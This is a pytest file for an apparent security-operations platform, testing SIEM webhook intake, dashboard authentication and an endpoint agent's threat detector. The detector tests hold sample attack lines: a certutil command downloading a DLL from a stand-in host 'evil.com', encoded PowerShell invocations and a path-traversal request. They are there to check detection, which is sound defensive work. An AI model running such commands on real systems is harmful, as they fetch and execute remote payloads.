"""
Fast, offline tests for the platform layer (adapters, webhook server, dashboard API,
agent detector). They never call an LLM or a threat-intel API, so CI stays quick and free.
"""

import importlib.util
import json
import os
import sys
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

# Must be set before the app modules import settings / compute paths.
os.environ["REPORTS_DIR"] = str(ROOT / "tests" / "_reports")
os.environ["WAZUH_WEBHOOK_TOKEN"] = "unit-test-token"
os.environ["GROQ_API_KEY"] = ""

WAZUH_ALERT = {
    "timestamp": "2025-01-15T10:23:45.000+0000",
    "rule": {"id": "100002", "level": 10, "description": "Suspicious PowerShell", "groups": ["windows"]},
    "agent": {"name": "HR-PC-21", "ip": "192.168.1.50"},
    "data": {"srcip": "185.220.101.34", "win": {"eventdata": {"commandLine": "powershell -enc SQBm", "user": "john"}}},
}


# ── settings ──────────────────────────────────────────────────────────────────
@pytest.mark.parametrize("value,expected", [
    ("", False), ("enter key", False), ("your_groq_api_key_here", False),
    ("enter secuirty token", False), ("gsk_real_looking_key_123", True),
])
def test_placeholder_secrets_are_not_real(value, expected):
    from socpilot.config.settings import _is_real_secret
    assert _is_real_secret(value) is expected


# ── adapters ──────────────────────────────────────────────────────────────────
def test_wazuh_adapter_extracts_iocs():
    from integrations.registry import get_adapter
    a = get_adapter("wazuh")
    text = a.normalize(WAZUH_ALERT)
    assert "185.220.101.34" in text and "HR-PC-21" in text and "powershell -enc" in text
    assert a.get_severity_level(WAZUH_ALERT) == 10


def test_generic_adapter_clamps_level_and_requires_content():
    from integrations.registry import get_adapter
    a = get_adapter("generic")
    assert a.get_severity_level({"level": 99}) == 15
    assert a.get_severity_level({"level": "abc"}) == 5
    with pytest.raises(ValueError):
        a.normalize({"host": "x"})
    assert "Failed password" in a.normalize({"host": "x", "message": "Failed password for root"})


# ── webhook server ────────────────────────────────────────────────────────────
@pytest.fixture()
def siem(monkeypatch):
    import siem_server
    monkeypatch.setattr(siem_server, "_run_investigation_sync", lambda *a, **k: None)
    monkeypatch.setattr(siem_server.settings, "wazuh_webhook_token", "unit-test-token")
    return TestClient(siem_server.app)


AUTH = {"Authorization": "Bearer unit-test-token"}


def test_siem_health_and_probe(siem):
    assert siem.get("/healthz").json() == {"status": "ok"}
    assert set(siem.get("/health").json()["supported_siems"]) >= {"wazuh", "generic"}


def test_webhook_requires_token(siem):
    assert siem.post("/webhook/wazuh", json=WAZUH_ALERT).status_code == 401
    assert siem.post("/webhook/wazuh", json=WAZUH_ALERT, headers={"Authorization": "Bearer nope"}).status_code == 401


def test_webhook_accepts_and_filters(siem):
    r = siem.post("/webhook/wazuh", json=WAZUH_ALERT, headers=AUTH)
    assert r.status_code == 202 and r.json()["thread_id"].startswith("wazuh-")

    low = json.loads(json.dumps(WAZUH_ALERT))
    low["rule"]["level"] = 2
    r = siem.post("/webhook/wazuh", json=low, headers=AUTH)
    assert r.status_code == 200 and r.json()["status"] == "skipped"


def test_webhook_rejects_bad_input(siem):
    assert siem.post("/webhook/nope", json={}, headers=AUTH).status_code == 404
    assert siem.post("/webhook/wazuh", content="not json", headers=AUTH).status_code == 400
    assert siem.post("/webhook/generic", json={"level": 9}, headers=AUTH).status_code == 422


# ── dashboard ─────────────────────────────────────────────────────────────────
@pytest.fixture()
def dash(tmp_path, monkeypatch):
    from dashboard import api_server
    monkeypatch.setattr(api_server, "REPORTS_DIR", tmp_path)
    (tmp_path / "RPT-1.json").write_text(json.dumps({
        "report_id": "RPT-1", "severity": "HIGH", "risk_score": 70, "escalation_required": True,
        "investigation_timestamp": "2025-01-15T10:00:00Z", "alert_summary": "x",
        "mitre_mappings": [{"technique_id": "T1059", "technique_name": "Cmd", "tactic": "Execution"}],
    }))
    return TestClient(api_server.app)


def test_dashboard_pages_and_agent_download(dash):
    assert "SOCPilot" in dash.get("/").text
    assert dash.get("/setup").status_code == 200
    assert dash.get("/dashboard").status_code == 200
    r = dash.get("/download/socpilot-agent.py")
    assert r.status_code == 200 and "SOCPilot Agent" in r.text
    assert dash.get("/healthz").json() == {"status": "ok"}


def test_dashboard_api(dash):
    assert dash.get("/api/reports").json()["reports"][0]["report_id"] == "RPT-1"
    stats = dash.get("/api/stats").json()
    assert stats["total_reports"] == 1 and stats["escalation_count"] == 1
    assert dash.get("/api/reports/RPT-1").status_code == 200
    assert dash.get("/api/reports/missing").status_code == 404
    assert dash.get("/api/reports/..%2Fsecret").status_code in (400, 404)
    # unknown API paths must 404 as JSON, not fall through to the SPA html
    r = dash.get("/api/does-not-exist")
    assert r.status_code == 404 and r.headers["content-type"].startswith("application/json")


# ── agent ─────────────────────────────────────────────────────────────────────
def _load_agent():
    spec = importlib.util.spec_from_file_location("socpilot_agent", ROOT / "agent" / "socpilot_agent.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_agent_detects_and_dedupes():
    agent = _load_agent()
    d = agent.Detector()
    line = "Jan 15 sshd[1]: Failed password for root from 185.220.101.34 port 22 ssh2"
    first = d.check(line)
    assert first and first[0] == "ssh-fail" and first[3]["src_ip"] == "185.220.101.34"
    assert d.check(line) is None                      # de-duplicated within the window
    assert d.check("Jan 15 kernel: all quiet") is None


def test_agent_burst_escalates():
    agent = _load_agent()
    d = agent.Detector()
    last = None
    for i in range(agent.BURST_THRESHOLD):
        last = d.check(f"sshd: Failed password for root from 10.0.0.{i} port 22")
    assert last and last[2] > 6 and "burst" in last[1]


def test_agent_catches_lolbins():
    agent = _load_agent()
    d = agent.Detector()
    assert d.check("certutil.exe -urlcache -split -f http://evil.com/p.dll")[0] == "certutil"
    assert d.check("powershell.exe -nop -enc SQBmAC")[0] == "ps-enc"


def test_dashboard_basic_auth(dash, monkeypatch):
    from dashboard import api_server
    monkeypatch.setattr(api_server, "_DASH_PASSWORD", "s3cret")
    r = dash.get("/api/reports")
    assert r.status_code == 401 and "Basic" in r.headers["www-authenticate"]
    assert dash.get("/api/reports", auth=("admin", "wrong")).status_code == 401
    assert dash.get("/api/reports", auth=("admin", "s3cret")).status_code == 200
    # page shell, website, probes stay reachable
    assert dash.get("/dashboard").status_code == 200
    assert dash.get("/healthz").status_code == 200


# ── report rendering ──────────────────────────────────────────────────────────
def _sample_report(**over):
    from socpilot.models.report_models import SOCReport
    base = dict(
        report_id="RPT-TEST-0001", alert_summary="Encoded PowerShell from external IP",
        extracted_iocs={"ip_addresses": ["185.120.33.8"], "hostnames": ["HR-PC-21"], "domains": []},
        risk_score=68, severity="HIGH", confidence_score=0.8, analyst_reasoning="Because.",
        recommended_actions=["Isolate host", "Reset credentials"], escalation_required=True,
    )
    base.update(over)
    return SOCReport(**base)


def test_markdown_template_is_packaged_and_renders():
    from socpilot.nodes.report_node import _render_markdown
    assert (ROOT / "socpilot" / "reports" / "templates" / "report.md.j2").exists()
    md = _render_markdown(_sample_report())
    assert "185.120.33.8" in md and "HR-PC-21" in md          # IoCs listed
    assert "No structured IoCs" not in md                      # regression: scoping bug
    assert "1. Isolate host" in md and "2. Reset credentials" in md
    assert not any(line.strip() == "1." for line in md.splitlines())   # regression: stray empty item


def test_markdown_template_empty_iocs_message():
    from socpilot.nodes.report_node import _render_markdown
    md = _render_markdown(_sample_report(extracted_iocs={"ip_addresses": []}))
    assert "No structured IoCs" in md
